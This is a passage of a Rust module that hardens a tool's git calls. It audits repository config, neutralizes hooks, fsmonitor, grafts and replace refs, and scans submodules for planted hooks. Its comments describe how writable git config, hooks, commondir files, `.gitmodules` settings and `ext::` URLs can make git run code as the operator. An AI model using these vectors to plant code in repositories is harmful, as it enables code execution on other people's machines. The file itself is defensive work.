//! Git queries backing the task/branch lifecycle (design D34.2).
//!
//! Everything here shells out to `git` in a working directory. jkb does not link a git
//! library: the authority on what merged is the user's own git, with their config, remotes
//! and refs — reimplementing that against a second implementation of the object model is
//! how the answer starts disagreeing with `git log`.

use std::collections::BTreeMap;
use std::fs;
use std::path::{Path, PathBuf};
use std::process::Command;

use anyhow::{Context, Result};
use jkb_fsm::Fact;

// Branch names tried, in order, when a repo does not say which branch is its trunk: the one list,
// in `jkb-types`, that the daemon's staging-only check for a landing reads too.
use jkb_types::DEFAULT_TRUNKS;

/// `git -C <dir> <args…>`, with the caller's repository selection stripped out.
///
/// EVERY git spawn in this module is built here. `GIT_DIR`, `GIT_WORK_TREE` and
/// `GIT_COMMON_DIR` outrank `-C`, so with `GIT_WORK_TREE` exported — the standard
/// bare-dotfiles shell recipe — `rev-parse --show-toplevel` answers somebody else's tree.
/// `repo::main_root` would then resolve that repository as "the repo", and `jkb task work`
/// creates a worktree under it and adds `/.jkb/` to its `.git/info/exclude`. jkb runs inside
/// other people's professional repositories and must not decorate them — the same rule that
/// keeps it from writing a git ref (D46). `scripts/lib.sh::_git` is this rule's shell half.
///
/// Everything that names a repository or a PART of one — six variables, not the three this
/// sentence claimed until round 28, when `jkb task work` was measured rewriting a foreign
/// repository's index through an inherited `GIT_INDEX_FILE`. `GIT_CONFIG_COUNT`/`GIT_CONFIG_PARAMETERS` inject
/// configuration and are deliberately left alone: this project's own dev container uses them
/// to carry `safe.directory` grants, and stripping those makes git refuse the checkout
/// outright.
///
/// **No hooks and no fsmonitor, ever** (design D52.11). A repository's own `.git/config` and
/// `.git/hooks` are writable from the dev container, and git runs whatever they name; jkb's plumbing
/// needs neither, and its only graft already ran hooks-off for its own reasons. What `-c` cannot
/// neutralize — a planted filter, textconv or pager — [`audit_repo_config`] refuses before every
/// call.
///
/// **And never into a submodule.** Recursing runs git inside the submodule under the submodule's own
/// config, which the audit does not judge (measured on git 2.51.1: a superproject `git status` ran a
/// clean filter planted in `.git/modules/sub/config`; with `diff.ignoreSubmodules=dirty` it did not,
/// and still reported a moved submodule commit). So jkb's git reads a submodule only as a commit its
/// superproject records — nothing about a submodule's own work tree reaches jkb's answers.
fn git_cmd(dir: &Path, args: &[&str]) -> Command {
    let all = neutralized(args);
    git_in(dir, &all)
}

/// How a git command is built: [`git_cmd`], or [`git_cmd_unreplaced`] for a read whose answer must
/// be the history the object ids name.
type GitBuild = fn(&Path, &[&str]) -> Command;

/// [`git_cmd`] with replace refs, grafts and lazy fetches off: the one place jkb's git reads history
/// as the object ids name it. git has two ways to rewrite history without changing an id, and the
/// dev container can write both: a replace ref under `.git/refs/replace`, and a line in
/// `.git/info/grafts` that gives a commit other parents. Either makes `merge-base`, `rev-list` and
/// `diff` walk a history the commits do not record, while `rev-parse` still prints the real id
/// (measured on git 2.51.1 by `a_replace_ref_does_not_make_a_branch_contain_main` and
/// `a_graft_does_not_make_a_branch_contain_main`). `GIT_NO_REPLACE_OBJECTS` turns off only the
/// first, so `GIT_GRAFT_FILE` points the second at [`NO_GRAFT_FILE`], which cannot exist; git reads
/// a missing graft file as no grafts. `.git/shallow` is left alone: it can only cut parents, so it
/// can make a branch look unrelated or behind, never containing a commit it lacks.
fn git_cmd_unreplaced(dir: &Path, args: &[&str]) -> Command {
    let mut cmd = git_cmd(dir, args);
    cmd.env("GIT_NO_REPLACE_OBJECTS", "1")
        .env("GIT_GRAFT_FILE", NO_GRAFT_FILE)
        .env("GIT_NO_LAZY_FETCH", "1");
    cmd
}

/// The graft file [`git_cmd_unreplaced`] names: a path under a file, so nothing can create it.
const NO_GRAFT_FILE: &str = "/dev/null/jkb-no-grafts";

/// How the audit runs one git command (`git -C <dir> <args>`) and collects its output.
pub(crate) type GitRun<'a> = &'a dyn Fn(&Path, &[&str]) -> std::io::Result<std::process::Output>;

/// [`GitRun`] as every caller here runs git: [`git_in`].
fn plain_run(dir: &Path, args: &[&str]) -> std::io::Result<std::process::Output> {
    git_in(dir, args).output()
}

/// [`NEUTRALIZERS`], then `args` with the submodule settings [`git_cmd`] describes.
fn neutralized<'a>(args: &[&'a str]) -> Vec<&'a str> {
    let mut all: Vec<&str> = NEUTRALIZERS.to_vec();
    let (options, sub_and_rest) = args.split_at(subcommand_at(args));
    all.extend_from_slice(options);
    if let Some((sub, rest)) = sub_and_rest.split_first() {
        all.push(sub);
        // On the command line as well as in `-c`: a tracked `.gitmodules` can set
        // `submodule.<name>.ignore=none`, which outranks `diff.ignoreSubmodules` — measured on git
        // 2.51.1, it put `status` back into the submodule, and the planted filter ran. The option is
        // the one thing a file in the repository cannot override.
        if matches!(*sub, "status" | "diff") {
            all.push("--ignore-submodules=dirty");
        }
        // And `checkout`/`switch` report local changes after moving, which enters every populated
        // submodule — `.gitmodules` `ignore=none` beats the `-c`, and a branch can bring a submodule
        // whose name only the TARGET tree's `.gitmodules` knows (measured on git 2.51.1: the planted
        // filter ran on `checkout --detach`, not on `checkout --quiet --detach`). `--quiet` skips that
        // report; errors still print.
        if matches!(*sub, "checkout" | "switch") {
            all.push("--quiet");
        }
        all.extend_from_slice(rest);
    }
    all
}

/// The git subcommands jkb's own git may run: each measured, on git 2.51.1 against a submodule whose
/// config holds a planted filter and whose `.gitmodules` says `ignore = none`, not to enter it under
/// [`git_cmd`]'s settings. `add -A`, `stash`, `cherry-pick` and `diff-index` did enter it, so a
/// subcommand is added here only with a measurement of its own — refused at runtime, in
/// [`checked`], rather than left to every caller to remember.
const SAFE_SUBCOMMANDS: &[&str] = &[
    "rev-parse",
    "symbolic-ref",
    "config",
    "worktree",
    "for-each-ref",
    "branch",
    "status",
    "diff",
    "ls-files",
    "rev-list",
    "switch",
    "checkout",
    "merge",
    "rebase",
    "reset",
    // Ref plumbing only: it reads and writes `refs/`, never an index or a work tree. Measured on
    // git 2.51.1 by `jkb_s_git_does_not_run_a_submodule_s_config` — and by hand without jkb's
    // settings at all, where a bare superproject `git status` ran the planted filter and a bare
    // `git update-ref -d` did not.
    "update-ref",
    // Only as `clean -fd` (one `-f`, no `-x`), which `prepare_graft_tree` runs: it deletes untracked
    // files and does not descend into a nested repository or submodule. Measured on git 2.51.1 by
    // `jkb_s_git_does_not_run_a_submodule_s_config`: the planted filter did not run, and an
    // untracked file inside the submodule survived while the superproject's own was removed.
    "clean",
    // Only in the tree pin's own throwaway repository (`IgnoreJudge`), which holds nothing but the
    // pinned tree's `.gitignore` files: no submodule, no index entries, no config but `git init`'s.
    // Never run in a request repository.
    "check-ignore",
    // Only as `trusted_base` runs it: `ls-remote --symref -- <url> HEAD`, the URL the audited
    // config names, with `GIT_ALLOW_PROTOCOL=https:ssh` (which outranks every `protocol.*` setting)
    // and the URL itself refused unless it is https, ssh or scp-like with no `<transport>::` and no
    // leading `-`. It reads no index and no work tree, so it cannot enter a submodule (measured on
    // git 2.51.1 by `jkb_s_git_does_not_run_a_submodule_s_config`), and what it executes is the
    // transport alone: ssh (the operator's own, from the environment and the global config — a
    // repository's `core.sshCommand` is refused by the audit first) or git's own https helper. A
    // hostile config was measured by `ls_remote_runs_nothing_a_repository_names`: an `ext::` URL,
    // a dash-led URL, an ssh host that is an option, `url.*.insteadOf` and `core.sshCommand` each
    // ran nothing.
    "ls-remote",
    // Only as `tree_diff` runs it in a REQUEST repository: `rev-list --objects --no-walk <base>`
    // piped to `pack-objects --stdout`, with replace refs and lazy fetches off. Object plumbing: no
    // index, no work tree, no submodule (measured on git 2.51.1 by
    // `jkb_s_git_does_not_run_a_submodule_s_config`). Its bytes are not trusted: they are indexed
    // by `index-pack` in the diff's own repository, which names every object by its own hash. The
    // land runner runs it the same way (`pack-objects --stdout --revs`) to export a reviewed head, and
    // the land gate indexes the bytes in its own object store.
    "pack-objects",
    // In the diff's own throwaway repository (`DiffRepo`), which holds nothing but the base's objects
    // and the pinned tree's: no work tree, no config but `git init`'s. And in a REQUEST repository as
    // the land runner's move-in runs it, `index-pack --stdin` of the gate's pack inside the REPO jail:
    // object plumbing that writes one pack under `objects/pack` and reads no index, work tree or
    // submodule (measured on git 2.51.1 by `jkb_s_git_does_not_run_a_submodule_s_config`).
    "index-pack",
    "fast-import",
    // Only in the diff's own throwaway repository (`DiffRepo`), as the Code tab's reads
    // (`gitrepo::code`) run them: the fork point over copied commits, and one path's entry and blob
    // in a copied base. No work tree, no index, no config but `git init`'s.
    "merge-base",
    "ls-tree",
    "cat-file",
    // Only as `jkb code branches` runs it in a REQUEST repository: `merge-tree --write-tree <trunk>
    // <tip>`, the squash-safe "would merging this change anything?" probe. Object plumbing: it writes
    // the merged tree's objects and reads no index, work tree or submodule — a submodule is a gitlink
    // it merges as a commit id (measured on git 2.51.1 by `jkb_s_git_does_not_run_a_submodule_s_config`).
    // A merge driver it could run is named in config (`merge.<driver>.driver`), which the audit
    // refuses before every call.
    "merge-tree",
];

/// Where the subcommand is in `args`: past any leading `-c <key>=<value>` pairs, the one global
/// option a caller passes.
fn subcommand_at(args: &[&str]) -> usize {
    let mut i = 0;
    while args.get(i) == Some(&"-c") {
        i += 2;
    }
    i.min(args.len())
}

/// Refuse a subcommand outside [`SAFE_SUBCOMMANDS`], then audit `dir` — what every jkb git call asks
/// before it runs.
fn checked(dir: &Path, args: &[&str]) -> Result<()> {
    allowed(args)?;
    audit_repo_config(dir)
}

/// Refuse a subcommand outside [`SAFE_SUBCOMMANDS`].
fn allowed(args: &[&str]) -> Result<()> {
    let sub = args.get(subcommand_at(args)).copied().unwrap_or_default();
    anyhow::ensure!(
        SAFE_SUBCOMMANDS.contains(&sub),
        "jkb's git does not run `git {sub}`: it is not among the subcommands measured not to enter a \
         submodule (design D52.11)"
    );
    Ok(())
}

/// The `-c` settings every jkb git call runs with ([`git_cmd`]).
const NEUTRALIZERS: &[&str] = &[
    "-c",
    "core.hooksPath=/dev/null",
    "-c",
    "core.fsmonitor=false",
    "-c",
    "diff.ignoreSubmodules=dirty",
    "-c",
    "submodule.recurse=false",
    "-c",
    "fetch.recurseSubmodules=false",
    "-c",
    "push.recurseSubmodules=no",
];

/// The **one** production `git` spawn in this module: `git -C <dir> <args>`, repository selection
/// scrubbed. [`git_cmd`] adds the neutralizers to it; [`audit_repo_config`] reads config through it.
fn git_in(dir: &Path, args: &[&str]) -> Command {
    let mut cmd = Command::new("git");
    cmd.arg("-C").arg(dir).args(args);
    scrub_repo_selection(&mut cmd);
    cmd
}

/// Whether `key` may appear in a repository's own config: the one allowlist, which the land runner's
/// trust base applies before every git operation it runs (`jkb_land_trust::git`) and this module before
/// every git call of its own.
pub(crate) use jkb_land_trust::git::config_key_allowed;

/// Refuse to run git in `dir` when its repository could make git run a program there (design D52.11,
/// hole H5): its **own** config — local, worktree, a file those include, or a submodule's — sets a key
/// outside [`config_key_allowed`], or its git directory takes its config and hooks from somewhere that
/// is not its repository ([`check_layout`]). Those files are writable from the dev container, so on
/// the host they are a way for anything in the container to run code as the operator.
///
/// Asked with `git config --list --show-origin --show-scope` and `git rev-parse`, which read config and
/// execute nothing (measured on git 2.51.1 against a planted fsmonitor, hooks path, include, pager and
/// filter). The operator's own scopes (`system`, `global`) and `command` (the environment's, e.g. the
/// container's `safe.directory` grants) are theirs, not the repository's, and are not judged — nor is
/// an `unknown` one outside the repository ([`judged_scope`]).
///
/// **Asked fresh before every git call.** It was once per directory per process, and the reap service
/// is one long process: a config it passed on its first pass was never read again, so a filter planted
/// afterwards ran on the next `git status` it made (measured on git 2.51.1). Two spawns per call is the
/// price of the answer being about now.
///
/// # Errors
/// The refusal, naming the key or file and how to remove it; or git not running at all.
pub(crate) fn audit_repo_config(dir: &Path) -> Result<()> {
    check_repo_config(dir)
}

/// [`check_repo_config`]'s refusal when git cannot read a repository's config at all — a config it
/// cannot parse, or a `.git` file naming a git directory that is gone. Nothing in it was judged, so
/// it is not a finding of a planted key, and the reap scan words it apart ([`crate::git_audit`]).
#[derive(Debug)]
pub(crate) struct ConfigUnreadable {
    dir: PathBuf,
    git_says: String,
}

impl std::fmt::Display for ConfigUnreadable {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        write!(
            f,
            "git could not read the config for {}: {}",
            self.dir.display(),
            self.git_says
        )
    }
}

impl std::error::Error for ConfigUnreadable {}

/// [`audit_repo_config`]'s check — also what the reap service's scan asks of every repository
/// (`git_audit`), so the two cannot come to disagree.
///
/// # Errors
/// As [`audit_repo_config`].
pub(crate) fn check_repo_config(dir: &Path) -> Result<()> {
    check_repo_config_with(dir, &plain_run)
}

/// [`check_repo_config`], its git calls run by `run`.
fn check_repo_config_with(dir: &Path, run: GitRun<'_>) -> Result<()> {
    let out = run(
        dir,
        &["config", "--list", "--show-origin", "--show-scope", "-z"],
    )
    .with_context(|| format!("reading {}'s git config", dir.display()))?;
    // Outside any repository `config --list` still lists the operator's own scopes and succeeds; a
    // failure is a config git cannot parse, which is no more trustworthy than a planted one.
    if !out.status.success() {
        return Err(ConfigUnreadable {
            dir: dir.to_path_buf(),
            git_says: String::from_utf8_lossy(&out.stderr).trim().to_owned(),
        }
        .into());
    }
    let layout = check_layout_with(dir, run)?;
    let git_dir = layout.as_ref().map(|(git_dir, _)| git_dir.clone());
    let repo = layout.and_then(|(_, common)| common.parent().map(Path::to_path_buf));
    let text = String::from_utf8_lossy(&out.stdout);
    let mut fields = text.split('\0');
    while let (Some(scope), Some(origin), Some(entry)) =
        (fields.next(), fields.next(), fields.next())
    {
        let file = origin.strip_prefix("file:").unwrap_or(origin);
        if !judged_scope(scope, file, repo.as_deref()) {
            continue;
        }
        let (key, value) = entry.split_once('\n').unwrap_or((entry, ""));
        // git writes a submodule's own `core.worktree`, pointing back at its checkout; jkb run inside
        // a submodule reads it as local config. Anywhere else it points checkout at any directory.
        if key == "core.worktree"
            && git_dir
                .as_deref()
                .is_some_and(|g| submodule_worktree(g, value))
        {
            continue;
        }
        refuse_key(dir, key, file, scope)?;
    }
    Ok(())
}

/// Whether a config entry `git config --list --show-scope` reports at `scope`, from `file`, is the
/// repository's to answer for. `local` and `worktree` are — a file the repository's config includes is
/// listed at the scope that included it. `system`, `global`, `command` and none are the operator's.
/// `unknown` is judged only when its file lies in the repository (`repo`, its top level; none when
/// git finds no readable repository, and then it is not judged): Apple's git
/// reads an extra, Xcode-owned layer — `/Library/Developer/CommandLineTools/usr/share/git-core/gitconfig`,
/// setting `credential.helper=osxkeychain` — and lists it as `unknown` (measured on git 2.50.1, Apple
/// Git-155), which refused every repository on a Mac until this.
fn judged_scope(scope: &str, file: &str, repo: Option<&Path>) -> bool {
    match scope {
        "system" | "global" | "command" | "" => false,
        "unknown" => {
            let file = fs::canonicalize(file).unwrap_or_else(|_| PathBuf::from(file));
            // No repository — outside one, or one git cannot read — has no config of its own.
            repo.is_some_and(|repo| file.starts_with(repo))
        }
        _ => true,
    }
}

fn refuse_key(dir: &Path, key: &str, file: &str, scope: &str) -> Result<()> {
    if config_key_allowed(key) {
        return Ok(());
    }
    anyhow::bail!(
        "refusing to run git in {}: its repository config sets `{key}` ({file}, {scope} scope), \
         which is not on jkb's list of repository-shape keys and can make git run a program. That \
         file is writable from the dev container (design D52.11). If you did not put it there, \
         remove it on the host: git config --file {file} --unset-all {key}",
        dir.display()
    )
}

/// Refuse a git directory that takes its config and hooks from somewhere other than its repository,
/// returning it and the common directory it does use (`None` outside any repository).
///
/// A `commondir` file in a git directory redirects git's config, hooks and refs to whatever it names,
/// and `.git/` is writable from the dev container around its read-only `config` and `hooks` binds
/// (measured on git 2.51.1: a planted `.git/commondir` made `rev-parse --git-common-dir` answer the
/// planted directory, whose config and hooks git then used). jkb's own git is judged on the config it
/// actually reads either way; this is for **your** git in the same directory, which runs the hooks
/// there — so jkb stops, and says so, rather than going on as if nothing were wrong.
///
/// A main repository's git directory is its own common directory. A linked worktree's is
/// `<common>/worktrees/<name>`, and a jkb session's common directory is its repository's `.git` —
/// asked of the session worktree itself, not of a submodule checked out inside it, whose git
/// directory is its own.
fn check_layout(dir: &Path) -> Result<Option<(PathBuf, PathBuf)>> {
    check_layout_with(dir, &plain_run)
}

/// [`check_layout`], its git calls run by `run`.
fn check_layout_with(dir: &Path, run: GitRun<'_>) -> Result<Option<(PathBuf, PathBuf)>> {
    let out = run(
        dir,
        &[
            "rev-parse",
            "--path-format=absolute",
            "--git-dir",
            "--git-common-dir",
        ],
    )
    .with_context(|| format!("locating {}'s git directory", dir.display()))?;
    if !out.status.success() {
        return Ok(None);
    }
    let text = String::from_utf8_lossy(&out.stdout);
    let mut lines = text.lines();
    let (Some(git_dir), Some(common)) = (lines.next(), lines.next()) else {
        return Ok(None);
    };
    let real = |p: &str| fs::canonicalize(p).unwrap_or_else(|_| PathBuf::from(p));
    let (git_dir, common) = (real(git_dir), real(common));
    let redirected = |from: &Path, to: &Path| -> anyhow::Error {
        anyhow::anyhow!(
            "refusing to run git in {}: its git directory {} takes its config and hooks from {} — \
             not its own repository. A `commondir` or `.git` file is writable from the dev container \
             (design D52.11), and git you run there would use that directory's hooks. If you did not \
             put it there, look at {}/commondir and {}/.git on the host.",
            dir.display(),
            from.display(),
            to.display(),
            from.display(),
            dir.display()
        )
    };
    if git_dir != common && git_dir.parent() != Some(common.join("worktrees").as_path()) {
        return Err(redirected(&git_dir, &common));
    }
    if let Some((main, root)) = session_of(&real(&dir.to_string_lossy())) {
        // A repository nested inside the session (a submodule) answers its own top level; the
        // session's own rule is for the session. Anything that cannot say is held to it.
        let top = run(
            dir,
            &["rev-parse", "--path-format=absolute", "--show-toplevel"],
        )
        .ok()
        .filter(|o| o.status.success())
        .map(|o| real(String::from_utf8_lossy(&o.stdout).trim()));
        let nested = top.is_some_and(|t| t != root && t.starts_with(&root));
        let Some(own) = main_git_dir_with(&main, run) else {
            return Err(redirected(&git_dir, &common));
        };
        // Nested, it must be one of the repository's own submodules: git keeps a linked worktree's
        // under `<main>/.git/worktrees/<name>/modules`, a checkout's under `<main>/.git/modules`.
        let submodule = common.starts_with(own.join("modules"))
            || (common.starts_with(own.join("worktrees"))
                && common.components().any(|c| c.as_os_str() == "modules"));
        if if nested { !submodule } else { common != own } {
            return Err(redirected(&git_dir, &common));
        }
    }
    Ok(Some((git_dir, common)))
}

/// The git directory of the main checkout at `main`, canonical: its `.git` when that is a directory,
/// as it is in every repository but one made with `--separate-git-dir` (or a submodule's checkout),
/// whose `.git` is a gitfile naming the git directory elsewhere — and then the directory git itself
/// resolves that file to. `None` when there is no `.git` at all, or git cannot say.
///
/// A gitfile here is writable from the dev container (D52.11), but a session adds no exposure by
/// trusting it: git run in the main checkout follows the same file. A `.git` DIRECTORY is still
/// (or anything else that is not a regular file) is taken as it is, never asked of git, so a
/// planted `commondir` inside it is refused as before.
fn main_git_dir_with(main: &Path, run: GitRun<'_>) -> Option<PathBuf> {
    let dot_git = main.join(".git");
    let meta = fs::symlink_metadata(&dot_git).ok()?;
    if !meta.is_file() {
        return Some(fs::canonicalize(&dot_git).unwrap_or(dot_git));
    }
    // A gitfile, so git reads it rather than walking up: with no `.git` at all it would answer an
    // enclosing repository's, which is not this checkout's (that case is `None` above).
    let out = run(main, &["rev-parse", "--path-format=absolute", "--git-dir"])
        .ok()
        .filter(|o| o.status.success())?;
    let dir = String::from_utf8_lossy(&out.stdout).trim().to_owned();
    (!dir.is_empty()).then(|| fs::canonicalize(&dir).unwrap_or_else(|_| PathBuf::from(dir)))
}

/// Whether `git_dir` is a submodule's git directory — under a repository's `.git/modules/`, or
/// `.git/worktrees/<name>/modules/` — whose `core.worktree` of `value` lands inside that repository's
/// tree and outside its `.git`.
fn submodule_worktree(git_dir: &Path, value: &str) -> bool {
    let Some(dot_git) = git_dir
        .ancestors()
        .find(|a| a.file_name().is_some_and(|n| n == ".git"))
    else {
        return false;
    };
    let Ok(rel) = git_dir.strip_prefix(dot_git) else {
        return false;
    };
    let parts: Vec<_> = rel
        .components()
        .map(std::path::Component::as_os_str)
        .collect();
    let in_modules = parts.first().is_some_and(|p| *p == "modules")
        || (parts.first().is_some_and(|p| *p == "worktrees")
            && parts.get(2).is_some_and(|p| *p == "modules"));
    let Some(top) = dot_git.parent() else {
        return false;
    };
    in_modules && inside(&git_dir.join(value), top, dot_git)
}

/// The repository a session worktree (`<main>/.jkb/work/<name>/…`, or a Claude Code worktree at
/// `<main>/.claude/worktrees/<name>/…`) belongs to, and the session worktree's own root. The roots
/// are `session`'s one rule ([`crate::session::session_root_of`]), not a second spelling here.
fn session_of(dir: &Path) -> Option<(PathBuf, PathBuf)> {
    crate::session::session_root_of(dir)
}

/// The deepest submodule nesting [`module_findings`] walks.
const MAX_MODULE_DEPTH: usize = 8;

/// What in `dir`'s **submodules** could make git run a program — for the reap scan to report, since
/// jkb's own git never enters a submodule ([`git_cmd`]) but yours does: a submodule git directory's own
/// config setting a key outside [`config_key_allowed`], or a `core.worktree` pointing outside the
/// superproject; a `commondir` in one, or a hook in its own `hooks/` that is neither git's sample nor
/// your template's; a symlinked submodule config, git directory, `modules/`, `hooks/` or `.git`; a `.gitmodules`
/// path outside its own checkout; a submodule checkout whose `.git` file points somewhere other than
/// a `modules/` this scan reads. Real git directories (those with a `HEAD`) under `<common>/modules`,
/// each `<common>/worktrees/*/modules`, and each un-absorbed submodule's own `.git/modules` are read,
/// and so is whatever git directory a submodule's `.git` file names — each once, and only its
/// top-level `config`: a loose ref that happens to be named `config` is not one. Submodules of
/// submodules are followed to [`MAX_MODULE_DEPTH`], and anything deeper is reported rather than
/// passed over.
pub(crate) fn module_findings(dir: &Path) -> Vec<String> {
    findings_with(dir, template_hooks(dir, None))
}

/// [`module_findings`], with your template's `hooks/` given.
fn findings_with(dir: &Path, template: Option<PathBuf>) -> Vec<String> {
    let Ok(Some((_, common))) = check_layout(dir) else {
        return Vec::new();
    };
    let Some(top) = common.parent().map(Path::to_path_buf) else {
        return Vec::new();
    };
    let mut scan = Scan {
        dir,
        top,
        common,
        out: Vec::new(),
        judged: std::collections::HashSet::new(),
        template,
    };
    let mut homes = vec![scan.common.join("modules")];
    if let Ok(entries) = fs::read_dir(scan.common.join("worktrees")) {
        for e in entries.flatten() {
            if e.file_type().is_ok_and(|t| t.is_symlink()) {
                scan.out
                    .push(format!("{} is a symlink", e.path().display()));
            } else {
                homes.push(e.path().join("modules"));
            }
        }
    }
    for home in &homes {
        scan.walk(home);
    }
    // The checkout's own `.gitmodules` — a session's, not the main checkout's — is what git reads
    // there.
    let work_top = git_in(
        dir,
        &["rev-parse", "--path-format=absolute", "--show-toplevel"],
    )
    .output()
    .ok()
    .filter(|o| o.status.success())
    .map_or_else(
        || scan.top.clone(),
        |o| PathBuf::from(String::from_utf8_lossy(&o.stdout).trim()),
    );
    scan.links(&work_top, homes);
    scan.out
}

/// How a submodule hook stands against your template's hook of the same name.
enum TemplateMatch {
    /// The same bytes, from a template outside the repositories: yours.
    Yours,
    /// No template hook, or different bytes.
    Not,
    /// The same bytes, from a template hook that really lies in `repos`, which the container writes.
    Beside { real: PathBuf, repos: PathBuf },
}

/// One reap scan of a repository's submodules: what it found, and the git directories it has
/// already judged — each once, however many ways it is reached.
struct Scan<'a> {
    dir: &'a Path,
    top: PathBuf,
    common: PathBuf,
    out: Vec<String>,
    judged: std::collections::HashSet<PathBuf>,
    /// Your `init.templateDir`'s `hooks/` ([`template_hooks`]).
    template: Option<PathBuf>,
}

/// The `hooks/` of the template git copies into every repository and submodule it creates — the
/// operator's, from the environment or the global or system config, never the repository's own,
/// which the container writes.
///
/// Read `--includes`, as git does when it copies the template: a dotfiles `[include]` that sets it
/// otherwise read as no template at all, and every hook it installs as planted (review round 9).
/// `global` names the global config file in place of git's own choice.
fn template_hooks(dir: &Path, global: Option<&Path>) -> Option<PathBuf> {
    if let Some(dir) = std::env::var_os("GIT_TEMPLATE_DIR") {
        return Some(PathBuf::from(dir).join("hooks"));
    }
    ["--global", "--system"].iter().find_map(|scope| {
        let mut cmd = git_in(
            dir,
            &[
                "config",
                scope,
                "--includes",
                "--type=path",
                "--get",
                "init.templateDir",
            ],
        );
        if let Some(global) = global {
            cmd.env("GIT_CONFIG_GLOBAL", global);
        }
        cmd.output()
            .ok()
            .filter(|o| o.status.success())
            .map(|o| PathBuf::from(String::from_utf8_lossy(&o.stdout).trim()).join("hooks"))
    })
}

impl Scan<'_> {
    /// Judge `gitdir` unless it already was; whether it was new.
    fn judge(&mut self, gitdir: &Path) -> bool {
        let key = fs::canonicalize(gitdir).unwrap_or_else(|_| gitdir.to_path_buf());
        if !self.judged.insert(key) {
            return false;
        }
        judge_module(self.dir, gitdir, &self.top, &self.common, &mut self.out);
        if !gitdir.join("commondir").exists() {
            self.judge_hooks(gitdir);
        }
        true
    }

    /// Whether `hook` is byte for byte the template hook `yours` — judged by where `yours` really is,
    /// through every symlink: one inside the tree that holds the repositories is the container's to
    /// write, so the same bytes planted there and in a submodule would pass as yours (review rounds
    /// 9–10: first the whole template was judged, which a hook symlinked into the repositories
    /// stepped around, and a standing finding against every repository hid a real one).
    fn template_match(&self, yours: &Path, hook: &Path) -> TemplateMatch {
        let Ok(real) = fs::canonicalize(yours) else {
            return TemplateMatch::Not;
        };
        if !matches!((fs::read(&real), fs::read(hook)), (Ok(a), Ok(b)) if a == b) {
            return TemplateMatch::Not;
        }
        match self.top.parent() {
            Some(repos) if real.starts_with(repos) => TemplateMatch::Beside {
                real,
                repos: repos.to_path_buf(),
            },
            _ => TemplateMatch::Yours,
        }
    }

    /// Report what could run from `gitdir`'s own `hooks/` for git you run there — measured on git
    /// 2.51.1, a planted `pre-commit` ran on `git -C sub commit` (review round 7). Git writes only
    /// `*.sample` files there, and copies your `init.templateDir`'s hooks in; anything else is
    /// reported, and so is a `hooks/` that cannot be listed — git needs only to search it to run a
    /// hook by name (round 8).
    fn judge_hooks(&mut self, gitdir: &Path) {
        let hooks = gitdir.join("hooks");
        match fs::symlink_metadata(&hooks) {
            Ok(m) if m.file_type().is_symlink() => {
                self.out.push(format!("{} is a symlink", hooks.display()));
                return;
            }
            Ok(_) => {}
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => return,
            Err(e) => {
                self.out
                    .push(format!("{} cannot be read: {e}", hooks.display()));
                return;
            }
        }
        let entries = match fs::read_dir(&hooks) {
            Ok(entries) => entries,
            Err(e) => {
                self.out
                    .push(format!("{} cannot be listed: {e}", hooks.display()));
                return;
            }
        };
        let template = self.template.clone();
        for e in entries {
            let e = match e {
                Ok(e) => e,
                Err(err) => {
                    self.out
                        .push(format!("{} cannot be listed: {err}", hooks.display()));
                    continue;
                }
            };
            let name = e.file_name();
            if name.to_string_lossy().ends_with(".sample") {
                continue;
            }
            let judged = template.as_ref().map_or(TemplateMatch::Not, |t| {
                self.template_match(&t.join(&name), &e.path())
            });
            match judged {
                TemplateMatch::Yours => {}
                TemplateMatch::Not => self.out.push(format!("{} is a hook", e.path().display())),
                // Say why, or it reads as planted and the fix looks like deleting your own hook
                // (review round 11).
                TemplateMatch::Beside { real, repos } => self.out.push(format!(
                    "{} is a hook — it matches your template's, but {} lies in {}, which the \
                     container writes, so it cannot vouch for it; move your template out",
                    e.path().display(),
                    real.display(),
                    repos.display()
                )),
            }
        }
    }

    /// Judge every git directory under the `modules/` directory `root`, at any nesting to
    /// [`MAX_MODULE_DEPTH`]. A symlink there, `root` included, is reported and never followed.
    fn walk(&mut self, root: &Path) {
        if fs::symlink_metadata(root).is_ok_and(|m| m.file_type().is_symlink()) {
            self.out.push(format!("{} is a symlink", root.display()));
            return;
        }
        let mut stack: Vec<(PathBuf, usize)> = vec![(root.to_path_buf(), 0)];
        while let Some((at, depth)) = stack.pop() {
            let Ok(entries) = fs::read_dir(&at) else {
                continue;
            };
            for e in entries.flatten() {
                let path = e.path();
                let Ok(kind) = e.file_type() else {
                    continue;
                };
                if kind.is_symlink() {
                    self.out.push(format!("{} is a symlink", path.display()));
                    continue;
                }
                if !kind.is_dir() {
                    continue;
                }
                if depth >= MAX_MODULE_DEPTH {
                    self.out
                        .push(format!("{} is nested too deep to scan", path.display()));
                    continue;
                }
                if path.join("HEAD").is_file() {
                    self.judge(&path);
                    stack.push((path.join("modules"), depth + 1));
                } else {
                    // A submodule name may hold `/`: its git directory is deeper.
                    stack.push((path, depth + 1));
                }
            }
        }
    }

    /// Each submodule checkout `.gitmodules` names under the checkout `work_top`, and theirs in turn,
    /// each checkout once. A path outside its checkout is reported and not followed — a hostile
    /// `path = .` would otherwise read the same file again at every level. A `.git` that is a
    /// symlink, cannot be read, or is a file pointing outside every `modules/` in `homes` is
    /// reported; one that is a git directory in its own right (not absorbed) is judged, and so is
    /// every git directory under its own `modules/`; one a `.git` file names is judged too, if the
    /// walk did not reach it — git you run in the superproject enters them all.
    fn links(&mut self, work_top: &Path, homes: Vec<PathBuf>) {
        let start = fs::canonicalize(work_top).unwrap_or_else(|_| work_top.to_path_buf());
        let mut seen = std::collections::HashSet::from([start.clone()]);
        // A checkout to read `.gitmodules` in, the `modules/` directories its submodules' git
        // directories may be in, and how deep it is.
        let mut stack = vec![(start, homes, 0)];
        while let Some((checkout, homes, depth)) = stack.pop() {
            for rel in submodule_paths(self.dir, &checkout) {
                let Ok(sub) = fs::canonicalize(checkout.join(&rel)) else {
                    // Not checked out.
                    continue;
                };
                if !sub.starts_with(&checkout) || sub == checkout {
                    self.out.push(format!(
                        "{} names `{rel}`, outside its own checkout",
                        checkout.join(".gitmodules").display()
                    ));
                    continue;
                }
                if !seen.insert(sub.clone()) {
                    continue;
                }
                let mut homes = homes.clone();
                if !self.follow(&sub, &mut homes) {
                    continue;
                }
                if depth + 1 >= MAX_MODULE_DEPTH {
                    self.out
                        .push(format!("{} is nested too deep to scan", sub.display()));
                    continue;
                }
                stack.push((sub, homes, depth + 1));
